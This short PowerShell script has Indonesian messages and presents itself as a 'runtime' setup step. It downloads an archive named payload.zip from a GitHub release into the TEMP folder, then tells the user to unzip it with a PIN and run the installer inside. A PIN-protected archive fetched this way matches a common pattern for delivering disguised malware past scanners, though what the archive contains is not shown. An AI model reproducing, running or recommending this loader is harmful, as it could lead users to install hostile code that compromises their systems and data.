$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-zz.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/josephxaanaai/peroxy-zz/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
